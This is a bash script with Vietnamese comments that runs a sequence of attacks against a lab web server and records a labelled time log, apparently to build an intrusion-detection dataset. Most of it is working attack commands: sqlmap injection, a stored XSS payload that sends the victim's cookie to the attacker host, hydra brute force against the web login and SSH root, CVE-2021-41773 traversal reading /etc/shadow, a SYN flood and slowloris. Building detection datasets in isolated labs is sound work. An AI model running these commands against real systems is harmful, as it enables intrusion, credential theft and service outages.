#!/usr/bin/env bash
###############################################################################
# attack_runner_v3.sh - Thu dataset: Nhom A (DVWA) + CVE-2021-41773 +
#                       Slowloris + SSH brute. CHAY TREN KALI.
# Tu ghi scenario_log.csv (nhan + moc thoi gian).
#
#   chmod +x attack_runner_v3.sh
#   ./attack_runner_v3.sh              # chay tat ca, REPEAT vong
#   ./attack_runner_v3.sh N0 K3 K7     # chi chay pha chon
###############################################################################
set -u

# ================= CAU HINH =================
ATTACKER_IP="172.16.1.10"
TARGET_IP="192.168.30.100"              # web server DMZ
URL="http://${TARGET_IP}"               # DVWA (cong 80)
PT_URL="http://${TARGET_IP}:8080"       # Apache 2.4.49 vulhub (CVE-2021-41773)
SSH_TARGET="192.168.30.100"             # may co SSH
DVWA_PHPSESSID="856o9ttt5ces5a21q05ijs4cf3"   # cookie DVWA (security=low)

WL_DIR="/usr/share/wordlists/dirb/common.txt"
# Gioi han wordlist brute-force de K5/K6 khong chay hang gio (chi can mau luu luong)
WL_PASS_FULL="/usr/share/wordlists/rockyou.txt"
WL_PASS="/tmp/pw_small.txt"
if [[ ! -f "$WL_PASS" ]]; then
  if [[ -f "$WL_PASS_FULL" ]]; then head -n 300 "$WL_PASS_FULL" > "$WL_PASS"
  elif [[ -f "${WL_PASS_FULL}.gz" ]]; then zcat "${WL_PASS_FULL}.gz" | head -n 300 > "$WL_PASS"
  else printf 'password\n123456\nadmin\nletmein\nroot\ntoor\nqwerty\n' > "$WL_PASS"; fi
fi
LOGFILE="scenario_log.csv"
REPEAT=${REPEAT:-3}        # so vong (chinh nhanh: REPEAT=2 ./attack_runner_v3.sh)
GAP=${GAP:-8}             # nghi giua cac kich ban (giay)
K8_SECS=${K8_SECS:-15}   # thoi gian SYN flood
K9_SECS=${K9_SECS:-30}   # thoi gian slowloris
# ============================================

[[ -f "$LOGFILE" ]] || echo "scenario_id,label,start_epoch,end_epoch,start_iso,end_iso,attacker_ip,target_ip,command" > "$LOGFILE"

run_phase() {
  local id="$1"; shift; local label="$1"; shift; local cmd="$*"
  echo ""; echo ">>> [$id] $label"
  local s si e ei; s=$(date +%s); si=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
  bash -c "$cmd"
  e=$(date +%s); ei=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
  local sc="${cmd//\"/\'}"; sc="${sc//$'\n'/ }"; sc="$(echo "$sc" | tr -s ' ')"
  echo "${id},${label},${s},${e},${si},${ei},${ATTACKER_IP},${TARGET_IP},\"${sc}\"" >> "$LOGFILE"
  echo ">>> [$id] xong. Nghi ${GAP}s"; sleep "$GAP"
}
SEL=("$@")
want(){ [[ ${#SEL[@]} -eq 0 ]] && return 0; for a in "${SEL[@]}"; do [[ "$a" == "$1" ]] && return 0; done; return 1; }
CK="PHPSESSID=${DVWA_PHPSESSID}; security=low"

echo "### THU DATASET v3 - $(date) | REPEAT=$REPEAT ###"

# -------- N0: BASELINE (normal) --------
if want N0; then
  run_phase "N0" "normal" "
    for i in \$(seq 1 80); do
      curl -s -o /dev/null ${URL}/ ;
      curl -s -o /dev/null ${URL}/login.php ;
      curl -s -o /dev/null -b '${CK}' ${URL}/index.php ;
      curl -s -o /dev/null -d 'username=admin&password=password&Login=Login' ${URL}/login.php ;
      ping -c 1 ${TARGET_IP} >/dev/null 2>&1 ;
      sleep 1 ;
    done
  "
fi

for r in $(seq 1 $REPEAT); do
  echo "===== VONG $r/$REPEAT ====="

  # K1 - Trinh sat: quet cong
  want K1 && run_phase "K1" "port_scan" "nmap -sS --top-ports 1000 --max-retries 1 --host-timeout 90s -T4 ${TARGET_IP}"

  # K2 - Forced browsing (Gobuster)
  want K2 && run_phase "K2" "forced_browsing" "gobuster dir -u ${URL}/ -w ${WL_DIR} -t 30 -q"

  # K3 - SQL Injection (SQLMap)
  if want K3; then
    if [[ "$DVWA_PHPSESSID" == "CHANGE_ME" ]]; then echo "!! Bo qua K3: chua dat DVWA_PHPSESSID"
    else run_phase "K3" "sql_injection" "sqlmap -u '${URL}/vulnerabilities/sqli/?id=1&Submit=Submit' --cookie='${CK}' --batch --dbs --technique=BEU --threads 4 --flush-session"; fi
  fi

  # K4 - Stored XSS (cookie stealing payload)
  if want K4; then
    if [[ "$DVWA_PHPSESSID" == "CHANGE_ME" ]]; then echo "!! Bo qua K4: chua dat DVWA_PHPSESSID"
    else run_phase "K4" "stored_xss" "curl -s -o /dev/null -b '${CK}' --data-urlencode 'txtName=hacker' --data-urlencode 'mtxMessage=<script>new Image().src=\"http://${ATTACKER_IP}/c?\"+document.cookie</script>' --data 'btnSign=Sign+Guestbook' ${URL}/vulnerabilities/xss_s/"; fi
  fi

  # K5 - Brute force login web (Hydra)
  want K5 && run_phase "K5" "web_bruteforce" "hydra -l admin -P ${WL_PASS} -t 8 -f ${TARGET_IP} http-post-form '/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed' || true"

  # K6 - Brute force SSH (Hydra)
  want K6 && run_phase "K6" "ssh_bruteforce" "hydra -l root -P ${WL_PASS} -t 8 -f ${SSH_TARGET} ssh || true"

  # K7 - CVE-2021-41773 Apache Path Traversal
  want K7 && run_phase "K7" "path_traversal" "
    for p in /etc/passwd /etc/hostname /etc/shadow; do
      curl -s --path-as-is -o /dev/null '${PT_URL}/icons/.%2e/%2e%2e/%2e%2e/%2e%2e'\$p ;
      curl -s --path-as-is '${PT_URL}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e'\$p | head -c 50 ;
    done
  "

  # K8 - TCP SYN Flood (hping3) - nguon that de gan nhan dung
  want K8 && run_phase "K8" "syn_flood" "sudo timeout ${K8_SECS} hping3 -S -p 80 --flood ${TARGET_IP} || true"

  # K9 - Slowloris (slowhttptest che do slow headers)
  want K9 && run_phase "K9" "slowloris" "slowhttptest -c 1000 -H -i 10 -r 200 -t GET -u ${URL} -x 24 -p 3 -l ${K9_SECS} 2>/dev/null || true"
done

echo ""; echo "### HOAN TAT. Nhan ghi trong: $LOGFILE ###"
cat "$LOGFILE"
